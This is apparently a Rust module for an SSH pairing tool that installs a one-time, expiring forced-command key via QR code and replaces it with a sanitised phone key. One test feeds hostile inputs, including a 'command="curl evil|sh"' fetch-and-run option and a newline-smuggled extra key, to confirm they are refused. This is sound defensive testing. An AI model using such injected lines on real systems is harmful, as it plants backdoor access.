//! `herdr-host pair` and `pair-accept`: put the phone's key on this machine
//! without typing an address, a user or a fingerprint.
//!
//! `pair` adds a throwaway key to `~/.ssh/authorized_keys` that can run one
//! command only, `pair-accept`, and shows a QR with everything the phone needs:
//! where to connect, who as, the host key to expect and that throwaway key. The
//! phone connects with it, sends its own public key, and `pair-accept` swaps
//! the throwaway line for it. Nothing else listens: it is the machine's own sshd.
//!
//! The throwaway line carries its own expiry and removes itself on use, so a
//! `pair` that was killed leaves a line that is dead after the expiry (the
//! next `pair` or `pair-accept` deletes it), and a QR photographed by someone
//! else works at most once, only before the phone's own attempt.

// A CLI: the forced command answers on stdout.
#![allow(clippy::print_stdout)]

use base64::engine::general_purpose::{STANDARD, STANDARD_NO_PAD, URL_SAFE_NO_PAD};
use base64::Engine as _;
use serde_json::json;
use sha2::{Digest, Sha256};
use std::fs::{self, File, OpenOptions};
use std::io::{self, BufRead, Read, Write};
use std::os::unix::fs::{DirBuilderExt, MetadataExt, OpenOptionsExt, PermissionsExt};
use std::path::PathBuf;
use std::process::{Command, Stdio};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

/// How long a QR works.
pub const DEFAULT_TTL: u64 = 300;
/// Marks the throwaway key's comment, followed by its id.
const MARK: &str = "herdr-pair-";
const KEY_TYPE: &str = "ssh-ed25519";
/// The shape of a public key's blob: length-prefixed name, length-prefixed key.
const BLOB_LEN: usize = 4 + 11 + 4 + 32;
const PHONE_COMMENT: &str = "herdr-mobile@phone";

// --- the authorized_keys text ------------------------------------------------

/// The line that lets the throwaway key run `pair-accept` and nothing else.
#[must_use]
pub fn pair_line(exe: &str, id: &str, expiry: u64, key_b64: &str) -> String {
    format!("restrict,command=\"{exe} pair-accept {id} {expiry}\" {KEY_TYPE} {key_b64} {MARK}{id}")
}

/// `(id, expiry)` of a throwaway line, or None for any other line.
fn pair_fields(line: &str) -> Option<(&str, u64)> {
    let id = line.rsplit_once(MARK)?.1.trim();
    let tail = line.split_once(" pair-accept ")?.1;
    let mut words = tail.split('"').next()?.split(' ');
    let (cmd_id, expiry) = (words.next()?, words.next()?);
    (cmd_id == id && words.next().is_none()).then_some(())?;
    Some((id, expiry.parse().ok()?))
}

fn without_expired(text: &str, now: u64) -> String {
    let mut out = String::with_capacity(text.len());
    for line in text.lines() {
        if matches!(pair_fields(line), Some((_, expiry)) if expiry <= now) {
            continue;
        }
        out.push_str(line);
        out.push('\n');
    }
    out
}

/// `text` with the throwaway line added (and any dead ones gone).
#[must_use]
pub fn with_pair_line(text: &str, line: &str, now: u64) -> String {
    let mut out = without_expired(text, now);
    out.push_str(line);
    out.push('\n');
    out
}

fn has_pair_line(text: &str, id: &str) -> bool {
    text.lines()
        .any(|l| pair_fields(l).is_some_and(|(i, _)| i == id))
}

/// Why `pair-accept` refused.
#[derive(Debug, PartialEq, Eq)]
pub enum Refusal {
    /// The code was used already, or never was one of ours.
    Used,
    Expired,
    /// What the phone sent is not an Ed25519 public key.
    BadKey,
}

impl Refusal {
    #[must_use]
    pub fn word(&self) -> &'static str {
        match self {
            Self::Used => "used",
            Self::Expired => "expired",
            Self::BadKey => "bad_key",
        }
    }
}

/// What `pair-accept` does to the file: the new text and the key it added, or
/// the new text (dead lines removed) and why it refused.
pub fn accept(
    text: &str,
    id: &str,
    now: u64,
    request: &str,
) -> Result<(String, String), (String, Refusal)> {
    let cleaned = without_expired(text, now);
    if !has_pair_line(&cleaned, id) {
        // Either spent, or this very line has just expired and was dropped.
        let why = if has_pair_line(text, id) {
            Refusal::Expired
        } else {
            Refusal::Used
        };
        return Err((cleaned, why));
    }
    let Some(key) = clean_key(request) else {
        return Err((cleaned, Refusal::BadKey));
    };
    let mut out = String::with_capacity(cleaned.len() + key.len() + 1);
    for line in cleaned.lines() {
        if pair_fields(line).is_some_and(|(i, _)| i == id) {
            continue;
        }
        out.push_str(line);
        out.push('\n');
    }
    // The same key twice would only make the list longer.
    let blob = key.split(' ').nth(1).unwrap_or_default();
    if !out
        .lines()
        .any(|l| l.split_whitespace().nth(1) == Some(blob))
    {
        out.push_str(&key);
        out.push('\n');
    }
    Ok((out, key))
}

/// `ssh-ed25519 <key> herdr-mobile@<label>` rebuilt from what the phone sent,
/// or None. Only the key is taken as given: options, extra words and a comment
/// that is not ours never reach `authorized_keys` (a pasted `command=` or a
/// newline there would be a back door).
fn clean_key(request: &str) -> Option<String> {
    let mut words = request.split_ascii_whitespace();
    let (kind, b64) = (words.next()?, words.next()?);
    let comment = words.next();
    if kind != KEY_TYPE || words.next().is_some() {
        return None;
    }
    let blob = STANDARD.decode(b64).ok()?;
    let mut shape = Vec::with_capacity(BLOB_LEN);
    shape.extend_from_slice(&11u32.to_be_bytes());
    shape.extend_from_slice(KEY_TYPE.as_bytes());
    shape.extend_from_slice(&32u32.to_be_bytes());
    if blob.len() != BLOB_LEN || blob[..shape.len()] != shape[..] {
        return None;
    }
    let label_ok = |c: &str| {
        c.strip_prefix("herdr-mobile@").is_some_and(|l| {
            (1..=48).contains(&l.len())
                && l.bytes()
                    .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
        })
    };
    let comment = comment.filter(|c| label_ok(c)).unwrap_or(PHONE_COMMENT);
    // Re-encoded, so a key whose base64 carried stray bits is not kept as sent.
    Some(format!("{KEY_TYPE} {} {comment}", STANDARD.encode(&blob)))
}

/// `SHA256:<base64>` of a key blob, as `ssh-keygen -l` and the app print it.
#[must_use]
pub fn fingerprint(blob: &[u8]) -> String {
    format!("SHA256:{}", STANDARD_NO_PAD.encode(Sha256::digest(blob)))
}

/// The fingerprints in `ssh-keyscan` output: Ed25519 alone when the machine
/// has one (it is what the phone negotiates first), else every key.
#[must_use]
pub fn host_fingerprints(keyscan: &str) -> Vec<String> {
    let mut ed = Vec::new();
    let mut other = Vec::new();
    for line in keyscan.lines().filter(|l| !l.starts_with('#')) {
        let mut words = line.split_ascii_whitespace().skip(1);
        let (Some(kind), Some(b64)) = (words.next(), words.next()) else {
            continue;
        };
        let Ok(blob) = STANDARD.decode(b64) else {
            continue;
        };
        let fp = fingerprint(&blob);
        let into = if kind == KEY_TYPE {
            &mut ed
        } else {
            &mut other
        };
        if !into.contains(&fp) {
            into.push(fp);
        }
    }
    if ed.is_empty() {
        other
    } else {
        ed
    }
}

// --- the QR text -------------------------------------------------------------

/// What the QR says. The phone reads exactly this (`pairing_payload.dart`):
/// `herdr-pair:1:` then `name|user|port|addresses|fingerprints|id|seed|expiry`,
/// lists comma-separated, fingerprints without their `SHA256:`, the seed
/// base64url. Plain text and short, because every byte is a bigger QR.
#[must_use]
#[allow(clippy::too_many_arguments)] // eight plain fields of one flat line
pub fn payload(
    name: &str,
    user: &str,
    port: u16,
    addresses: &[String],
    fingerprints: &[String],
    id: &str,
    seed: &[u8; 32],
    expiry: u64,
) -> String {
    let name: String = name
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || matches!(c, ' ' | '.' | '_' | '-'))
        .take(24)
        .collect();
    let fps: Vec<&str> = fingerprints
        .iter()
        .map(|f| f.trim_start_matches("SHA256:"))
        .collect();
    format!(
        "herdr-pair:1:{name}|{user}|{port}|{}|{}|{id}|{}|{expiry}",
        addresses.join(","),
        fps.join(","),
        URL_SAFE_NO_PAD.encode(seed)
    )
}

// --- the machine -------------------------------------------------------------

struct Machine {
    home: PathBuf,
}

impl Machine {
    fn auth_path(&self) -> PathBuf {
        self.home.join(".ssh").join("authorized_keys")
    }

    /// Runs `f` while holding the pairing lock, so two `pair-accept`s (or one
    /// and a `pair`) never rewrite the file over each other.
    fn locked<T>(&self, f: impl FnOnce() -> io::Result<T>) -> io::Result<T> {
        let dir = self.home.join(".herdr-mobile");
        fs::DirBuilder::new()
            .recursive(true)
            .mode(0o700)
            .create(&dir)?;
        let lock = OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(false)
            .mode(0o600)
            .open(dir.join("pair.lock"))?;
        rustix::fs::flock(&lock, rustix::fs::FlockOperation::LockExclusive)?;
        f()
    }

    fn read_keys(&self) -> io::Result<String> {
        match fs::read_to_string(self.auth_path()) {
            Err(e) if e.kind() == io::ErrorKind::NotFound => Ok(String::new()),
            other => other,
        }
    }

    /// Rewrites the file in place (a symlinked `authorized_keys` stays one).
    fn write_keys(&self, text: &str) -> io::Result<()> {
        let dir = self.home.join(".ssh");
        fs::DirBuilder::new()
            .recursive(true)
            .mode(0o700)
            .create(&dir)?;
        let mut file = OpenOptions::new()
            .create(true)
            .write(true)
            .truncate(true)
            .mode(0o600)
            .open(self.auth_path())?;
        file.write_all(text.as_bytes())
    }

    /// Where sshd will refuse to read the keys: a group- or world-writable
    /// home, `.ssh` or file (StrictModes).
    fn loose_permissions(&self) -> Vec<PathBuf> {
        [self.home.clone(), self.home.join(".ssh"), self.auth_path()]
            .into_iter()
            .filter(|p| fs::metadata(p).is_ok_and(|m| m.permissions().mode() & 0o022 != 0))
            .collect()
    }
}

/// What to run when `authorized_keys` (or its folder) refuses a write: on a
/// Mac the usual cause is a file or folder owned by root (an earlier `sudo
/// ssh-copy-id`), or a read-only file. Names what it found, so the fix is
/// one command, not a guess; `chmod 755` only makes sshd ignore the file.
fn permission_hint(machine: &Machine) -> String {
    let me = rustix::process::getuid().as_raw();
    let problem = |path: &PathBuf, shown: &str| -> Option<String> {
        let m = fs::metadata(path).ok()?;
        if m.uid() != me {
            Some(format!(
                "{shown} is owned by uid {owner}, not you (uid {me}) — run `sudo chown $USER {shown}`",
                owner = m.uid()
            ))
        } else if m.permissions().mode() & 0o200 == 0 {
            Some(format!(
                "{shown} is read-only (mode {:04o}) — run `chmod u+w {shown}`",
                m.permissions().mode() & 0o777
            ))
        } else {
            None
        }
    };
    problem(&machine.auth_path(), "~/.ssh/authorized_keys")
        .or_else(|| problem(&machine.home.join(".ssh"), "~/.ssh"))
        .unwrap_or_else(|| {
            "check ownership and permissions of ~/.ssh and ~/.ssh/authorized_keys \
             (e.g. `sudo chown $USER ~/.ssh ~/.ssh/authorized_keys; chmod 700 ~/.ssh; chmod 600 ~/.ssh/authorized_keys`)"
                .to_string()
        })
}

fn now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
}

fn random<const N: usize>() -> io::Result<[u8; N]> {
    let mut bytes = [0u8; N];
    File::open("/dev/urandom")?.read_exact(&mut bytes)?;
    Ok(bytes)
}

fn hex(bytes: &[u8]) -> String {
    bytes.iter().map(|b| format!("{b:02x}")).collect()
}

/// `pair-accept ID EXPIRY`: the forced command. Reads the phone's public key
/// from stdin, swaps the throwaway line for it, answers one JSON line.
#[must_use]
pub fn cmd_accept(args: &[String]) -> i32 {
    let Some(id) = args.first() else { return 2 };
    let Some(home) = std::env::var_os("HOME").map(PathBuf::from) else {
        return 2;
    };
    let mut request = String::new();
    let _ = io::stdin().lock().take(2048).read_line(&mut request);
    let machine = Machine { home };
    let result = machine.locked(|| {
        let text = machine.read_keys()?;
        match accept(&text, id, now(), &request) {
            Ok((next, key)) => {
                machine.write_keys(&next)?;
                Ok(Ok(key))
            }
            Err((next, why)) => {
                if next != text {
                    machine.write_keys(&next)?;
                }
                Ok(Err(why))
            }
        }
    });
    let answer = match result {
        Ok(Ok(_)) => json!({"ok": true}),
        Ok(Err(why)) => json!({"ok": false, "error": why.word()}),
        Err(e) => json!({"ok": false, "error": "failed", "detail": e.to_string()}),
    };
    println!("{answer}");
    i32::from(answer["ok"] != true)
}

fn say(line: &str) {
    eprintln!("{line}");
}

/// `pair [--host ADDR]… [--port N] [--ttl SECONDS]`.
#[must_use]
pub fn cmd_pair(args: &[String]) -> i32 {
    let mut hosts = Vec::new();
    let (mut port, mut ttl) = (22u16, DEFAULT_TTL);
    let mut i = 0;
    while i < args.len() {
        let value = args.get(i + 1);
        match (args[i].as_str(), value) {
            ("--host", Some(v)) => hosts.push(v.clone()),
            ("--port", Some(v)) => match v.parse() {
                Ok(p) => port = p,
                Err(_) => return usage("--port is a number"),
            },
            ("--ttl", Some(v)) => match v.parse() {
                Ok(t) if (10..=3600).contains(&t) => ttl = t,
                _ => return usage("--ttl is 10 to 3600 seconds"),
            },
            _ => return usage("pair [--host ADDRESS]… [--port N] [--ttl SECONDS]"),
        }
        i += 2;
    }
    match run_pair(hosts, port, ttl) {
        Ok(code) => code,
        Err(message) => {
            say(&format!("herdr-mobile: {message}"));
            1
        }
    }
}

fn usage(text: &str) -> i32 {
    say(&format!("herdr-mobile: {text}"));
    keeper::exit::USAGE
}

/// The addresses the phone may try, best first: a Tailscale address, which
/// works from anywhere, then the one this machine reaches the network with.
fn addresses() -> Vec<String> {
    let mut found = Vec::new();
    if let Ok(out) = Command::new("tailscale")
        .args(["ip", "-4"])
        .stderr(Stdio::null())
        .output()
    {
        if out.status.success() {
            if let Some(ip) = String::from_utf8_lossy(&out.stdout).lines().next() {
                found.push(ip.trim().to_string());
            }
        }
    }
    // Connecting a UDP socket sends nothing: it only asks the routing table.
    let lan = std::net::UdpSocket::bind("0.0.0.0:0").and_then(|s| {
        s.connect("192.0.2.1:9")?;
        s.local_addr()
    });
    if let Ok(addr) = lan {
        if !addr.ip().is_loopback() && !addr.ip().is_unspecified() {
            found.push(addr.ip().to_string());
        }
    }
    found.retain(|a| !a.is_empty());
    found
}

fn keyscan(port: u16) -> String {
    Command::new("ssh-keyscan")
        .args(["-T", "5", "-p", &port.to_string(), "127.0.0.1"])
        .stderr(Stdio::null())
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).into_owned())
        .unwrap_or_default()
}

/// The QR ground for the terminal in use: pure black on pure white, in the
/// strongest colour the terminal advertises, so no theme can grey it out.
/// The 8-colour white (`47`) is theme-defined — many themes render it as
/// grey, and a grey QR does not scan until the text is selected.
fn ground_for(
    colorterm: Option<&str>,
    term: Option<&str>,
    term_program: Option<&str>,
) -> &'static str {
    const TRUECOLOR: &str = "\x1b[38;2;0;0;0;48;2;255;255;255m";
    const COLOR256: &str = "\x1b[38;5;16;48;5;231m";
    const EIGHT: &str = "\x1b[30;47m";
    if matches!(colorterm, Some("truecolor") | Some("24bit")) {
        return TRUECOLOR;
    }
    match term_program {
        Some("iTerm.app") | Some("WezTerm") | Some("ghostty") | Some("vscode") | Some("Hyper") => {
            return TRUECOLOR;
        }
        // Terminal.app does 256 colours, not truecolour.
        Some("Apple_Terminal") => return COLOR256,
        _ => {}
    }
    if term.is_some_and(|t| t.contains("256color")) {
        return COLOR256;
    }
    EIGHT
}

fn draw(text: &str) -> Result<String, String> {
    let ground = ground_for(
        std::env::var("COLORTERM").ok().as_deref(),
        std::env::var("TERM").ok().as_deref(),
        std::env::var("TERM_PROGRAM").ok().as_deref(),
    );
    draw_with(text, ground)
}

/// One block-drawing QR on `ground` (see `ground_for`).
fn draw_with(text: &str, ground: &str) -> Result<String, String> {
    use qrcode::render::unicode::Dense1x2;
    let code = qrcode::QrCode::with_error_correction_level(text, qrcode::EcLevel::L)
        .map_err(|e| format!("the QR does not fit: {e}"))?;
    let art = code.render::<Dense1x2>().quiet_zone(true).build();
    Ok(art
        .lines()
        .map(|l| format!("{ground}{l}\x1b[0m\n"))
        .collect())
}

fn run_pair(mut hosts: Vec<String>, port: u16, ttl: u64) -> Result<i32, String> {
    let home = std::env::var_os("HOME")
        .map(PathBuf::from)
        .ok_or("pair needs $HOME")?;
    let info = crate::serve::host_info(&home);
    let exe = std::env::current_exe()
        .and_then(fs::canonicalize)
        .map_err(|e| format!("cannot find itself: {e}"))?
        .to_string_lossy()
        .into_owned();
    // So that `herdr-host pair` works the next time, and from the phone's list.
    crate::install::link_current(&home, std::path::Path::new(&exe));
    // The path goes into a line sshd hands to a shell.
    if !exe
        .bytes()
        .all(|b| b.is_ascii_alphanumeric() || b"/._+-".contains(&b))
    {
        return Err(format!("{exe} has characters a pairing line cannot carry; install herdr-host in a plainer path"));
    }
    let fingerprints = host_fingerprints(&keyscan(port));
    if fingerprints.is_empty() {
        return Err(format!(
            "no SSH server answers on port {port} here (or ssh-keyscan is missing). Turn it on first: \
             Remote Login in macOS System Settings, or `sudo systemctl enable --now ssh` on Linux. \
             If it listens on another port, run `pair --port N`."
        ));
    }
    if hosts.is_empty() {
        hosts = addresses();
    }
    if hosts.is_empty() {
        return Err("no network address found; give one with --host".into());
    }
    let seed = random::<32>().map_err(|e| format!("no randomness: {e}"))?;
    let id = hex(&random::<8>().map_err(|e| format!("no randomness: {e}"))?);
    let public = ed25519_compact::KeyPair::from_seed(ed25519_compact::Seed::new(seed)).pk;
    let mut blob = Vec::with_capacity(BLOB_LEN);
    blob.extend_from_slice(&11u32.to_be_bytes());
    blob.extend_from_slice(KEY_TYPE.as_bytes());
    blob.extend_from_slice(&32u32.to_be_bytes());
    blob.extend_from_slice(public.as_ref());
    let expiry = now() + ttl;
    let line = pair_line(&exe, &id, expiry, &STANDARD.encode(&blob));
    let text = payload(
        info.hostname.split('.').next().unwrap_or(""),
        &info.user,
        port,
        &hosts,
        &fingerprints,
        &id,
        &seed,
        expiry,
    );
    let qr = draw(&text)?;

    let machine = Machine { home };
    let before = match machine.locked(|| {
        let text = machine.read_keys()?;
        let before = without_expired(&text, now());
        machine.write_keys(&with_pair_line(&text, &line, now()))?;
        Ok(before)
    }) {
        Ok(before) => before,
        Err(e) if e.kind() == io::ErrorKind::PermissionDenied => {
            return Err(format!(
                "cannot write ~/.ssh/authorized_keys: permission denied — {}",
                permission_hint(&machine)
            ));
        }
        Err(e) => return Err(format!("cannot write ~/.ssh/authorized_keys: {e}")),
    };

    for p in machine.loose_permissions() {
        say(&format!(
            "warning: {} is writable by others; sshd will ignore the keys until you run `chmod go-w {}`",
            p.display(),
            p.display()
        ));
    }
    let lasts = if ttl.is_multiple_of(60) {
        format!("{} min", ttl / 60)
    } else {
        format!("{ttl} s")
    };
    say(&format!(
        "\nPair this machine with herdr-mobile\n  {}@{}  ·  {}\n  host key {}\n\n\
         In the app: Add machine › Scan QR code. The code works once and expires in {lasts}.\n",
        info.user,
        info.hostname,
        hosts.join(", "),
        fingerprints.join(", ")
    ));
    eprint!("{qr}");
    say(&format!(
        "\nNo camera? Copy this, then in the app choose “Paste code”:\n\x1b[2m{text}\x1b[0m\n"
    ));
    say("Waiting for the phone… (Ctrl-C to stop)");

    loop {
        std::thread::sleep(Duration::from_millis(300));
        let current = machine.locked(|| machine.read_keys()).unwrap_or_default();
        if !has_pair_line(&current, &id) {
            let added: Vec<&str> = current
                .lines()
                .filter(|l| !before.lines().any(|b| b == *l))
                .collect();
            if added.is_empty() {
                say("The pairing line is gone, but no key was added.");
                return Ok(1);
            }
            for key in added {
                let fp = key
                    .split(' ')
                    .nth(1)
                    .and_then(|b| STANDARD.decode(b).ok())
                    .map(|b| fingerprint(&b))
                    .unwrap_or_default();
                say(&format!(
                    "Paired: {} ({fp}). Remove its line from ~/.ssh/authorized_keys to revoke.",
                    key.split(' ').nth(2).unwrap_or("phone")
                ));
            }
            return Ok(0);
        }
        if now() >= expiry {
            let _ = machine.locked(|| {
                let text = machine.read_keys()?;
                machine.write_keys(&without_expired(&text, now()))
            });
            return Err("nobody scanned it in time; the code is dead. Run pair again.".into());
        }
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    const NOW: u64 = 1_000;
    // A real 32-byte Ed25519 public key blob.
    fn key(comment: &str) -> String {
        let mut blob = Vec::new();
        blob.extend_from_slice(&11u32.to_be_bytes());
        blob.extend_from_slice(KEY_TYPE.as_bytes());
        blob.extend_from_slice(&32u32.to_be_bytes());
        blob.extend_from_slice(&[7u8; 32]);
        format!("{KEY_TYPE} {} {comment}", STANDARD.encode(blob))
    }
    fn line(id: &str, expiry: u64) -> String {
        pair_line(
            "/h/.herdr-mobile/bin/herdr-host-1",
            id,
            expiry,
            "AAAAC3NzaC1lZDI1NTE5AAAAIAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8g",
        )
    }

    #[test]
    fn the_phones_key_replaces_the_throwaway_line_and_other_keys_stay() {
        let text = format!("ssh-ed25519 AAAAold me@laptop\n{}\n", line("aa", NOW + 60));
        let (out, added) = accept(&text, "aa", NOW, &key("herdr-mobile@pixel")).unwrap();
        assert_eq!(
            out,
            format!(
                "ssh-ed25519 AAAAold me@laptop\n{}\n",
                key("herdr-mobile@pixel")
            )
        );
        assert_eq!(added, key("herdr-mobile@pixel"));
    }

    #[test]
    fn a_file_without_a_final_newline_does_not_glue_the_new_key_on() {
        let text = format!("ssh-ed25519 AAAAold me@laptop\n{}", line("aa", NOW + 60));
        let (out, _) = accept(&text, "aa", NOW, &key("herdr-mobile@p")).unwrap();
        assert!(
            out.lines().all(|l| l.matches("ssh-ed25519").count() == 1),
            "{out}"
        );
        let bare = "ssh-ed25519 AAAAold me@laptop";
        let (out, _) = accept(
            &format!("{bare}\n{}", line("bb", NOW + 5)),
            "bb",
            NOW,
            &key("herdr-mobile@p"),
        )
        .unwrap();
        assert!(out.starts_with(&format!("{bare}\n")));
    }

    #[test]
    fn a_code_works_once() {
        let text = format!("{}\n", line("aa", NOW + 60));
        let (after, _) = accept(&text, "aa", NOW, &key("herdr-mobile@p")).unwrap();
        let (_, why) = accept(&after, "aa", NOW, &key("herdr-mobile@q")).unwrap_err();
        assert_eq!(why, Refusal::Used);
    }

    #[test]
    fn an_expired_code_is_refused_and_removed() {
        let text = format!("keep\n{}\n", line("aa", NOW));
        let (next, why) = accept(&text, "aa", NOW, &key("herdr-mobile@p")).unwrap_err();
        assert_eq!(why, Refusal::Expired);
        assert_eq!(next, "keep\n");
    }

    #[test]
    fn other_dead_lines_are_swept_but_live_ones_are_not() {
        let text = format!("{}\n{}\n", line("dead", NOW - 1), line("live", NOW + 60));
        let (out, _) = accept(&text, "live", NOW, &key("herdr-mobile@p")).unwrap();
        assert!(!out.contains("pair-accept"));
        let swept = with_pair_line(&text, &line("new", NOW + 60), NOW);
        assert!(!swept.contains("dead") && swept.contains("live") && swept.contains("new"));
    }

    #[test]
    fn what_the_phone_sends_cannot_add_options_or_lines() {
        let blob = key("x").split(' ').nth(1).unwrap().to_string();
        let text = format!("{}\n", line("aa", NOW + 60));
        for hostile in [
            format!("command=\"curl evil|sh\" {KEY_TYPE} {blob}"),
            format!("{KEY_TYPE} {blob} herdr-mobile@p extra"),
            format!("{KEY_TYPE} {blob} a\nssh-ed25519 AAAAevil x"),
            format!("ssh-rsa {blob} herdr-mobile@p"),
            format!("{KEY_TYPE} AAAA herdr-mobile@p"),
            String::new(),
        ] {
            let got = accept(&text, "aa", NOW, &hostile);
            assert_eq!(got.unwrap_err().1, Refusal::BadKey, "{hostile:?}");
        }
        // A comment that is not ours is replaced, never trusted.
        let (_, added) =
            accept(&text, "aa", NOW, &format!("{KEY_TYPE} {blob} root@evil\n")).unwrap();
        assert!(added.ends_with(PHONE_COMMENT), "{added}");
        let (_, added) = accept(
            &text,
            "aa",
            NOW,
            &format!("{KEY_TYPE} {blob} herdr-mobile@a'b"),
        )
        .unwrap();
        assert!(added.ends_with(PHONE_COMMENT), "{added}");
    }

    #[test]
    fn a_key_already_listed_is_not_added_twice() {
        let text = format!("{}\n{}\n", key("herdr-mobile@old"), line("aa", NOW + 60));
        let (out, _) = accept(&text, "aa", NOW, &key("herdr-mobile@new")).unwrap();
        assert_eq!(out.lines().filter(|l| l.contains(KEY_TYPE)).count(), 1);
    }

    #[test]
    fn a_line_with_another_id_is_not_ours_to_take() {
        let text = format!("{}\n", line("aa", NOW + 60));
        assert_eq!(
            accept(&text, "bb", NOW, &key("herdr-mobile@p"))
                .unwrap_err()
                .1,
            Refusal::Used
        );
    }

    #[test]
    fn host_fingerprints_prefer_ed25519() {
        // One Ed25519 wins over the rest; a host without one gets all it has.
        let ed = key("");
        let ed = ed.trim_end();
        let scan =
            format!("# 127.0.0.1:22 SSH-2.0\n127.0.0.1 {ed}\n127.0.0.1 ssh-rsa AAAAB3NzaC1yc2E=\n");
        assert_eq!(host_fingerprints(&scan).len(), 1);
        let no_ed =
            "127.0.0.1 ssh-rsa AAAAB3NzaC1yc2E=\n127.0.0.1 ecdsa-sha2-nistp256 AAAAE2VjZHNh\n";
        assert_eq!(host_fingerprints(no_ed).len(), 2);
        assert!(host_fingerprints("").is_empty());
    }

    #[test]
    fn the_payload_keeps_its_fields_in_order_and_stays_small() {
        let fp = vec!["SHA256:abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNO12".to_string()];
        let text = payload(
            "build box!|",
            "me",
            22,
            &["100.64.0.2".into(), "192.168.1.20".into()],
            &fp,
            "0011223344556677",
            &[9; 32],
            1234,
        );
        assert!(
            text.starts_with("herdr-pair:1:build box|me|22|100.64.0.2,192.168.1.20|abcdefgh"),
            "{text}"
        );
        assert_eq!(text.split('|').count(), 8);
        assert!(text.len() < 260, "{}", text.len());
        // Every row sits on the ground it was given, and resets after it.
        let art = draw_with(&text, ground_for(Some("truecolor"), None, None)).unwrap();
        for row in art.lines() {
            assert!(
                row.starts_with("\x1b[38;2;0;0;0;48;2;255;255;255m"),
                "{row:?}"
            );
            assert!(row.ends_with("\x1b[0m"), "{row:?}");
        }
    }

    #[test]
    fn the_ground_uses_the_strongest_colour_the_terminal_advertises() {
        let truecolor = "\x1b[38;2;0;0;0;48;2;255;255;255m";
        let color256 = "\x1b[38;5;16;48;5;231m";
        let eight = "\x1b[30;47m";
        assert_eq!(
            ground_for(Some("truecolor"), Some("xterm"), None),
            truecolor
        );
        assert_eq!(ground_for(Some("24bit"), None, None), truecolor);
        assert_eq!(
            ground_for(None, Some("xterm"), Some("iTerm.app")),
            truecolor
        );
        assert_eq!(ground_for(None, Some("xterm"), Some("WezTerm")), truecolor);
        assert_eq!(ground_for(None, Some("xterm"), Some("ghostty")), truecolor);
        assert_eq!(
            ground_for(None, Some("apple_Terminal"), Some("Apple_Terminal")),
            color256
        );
        assert_eq!(ground_for(None, Some("xterm-256color"), None), color256);
        assert_eq!(ground_for(None, Some("xterm"), None), eight);
        assert_eq!(ground_for(None, None, None), eight);
    }

    #[test]
    fn a_read_only_authorized_keys_says_chmod_u_plus_w() {
        use std::os::unix::fs::PermissionsExt;
        let home = std::env::temp_dir().join(format!("herdr-pair-hint-{}", std::process::id()));
        let _ = fs::remove_dir_all(&home);
        let ssh = home.join(".ssh");
        fs::create_dir_all(&ssh).unwrap();
        let keys = ssh.join("authorized_keys");
        fs::write(&keys, "").unwrap();
        fs::set_permissions(&keys, fs::Permissions::from_mode(0o444)).unwrap();
        let hint = permission_hint(&Machine { home: home.clone() });
        fs::remove_dir_all(&home).unwrap();
        assert!(hint.contains("chmod u+w ~/.ssh/authorized_keys"), "{hint}");
    }
}
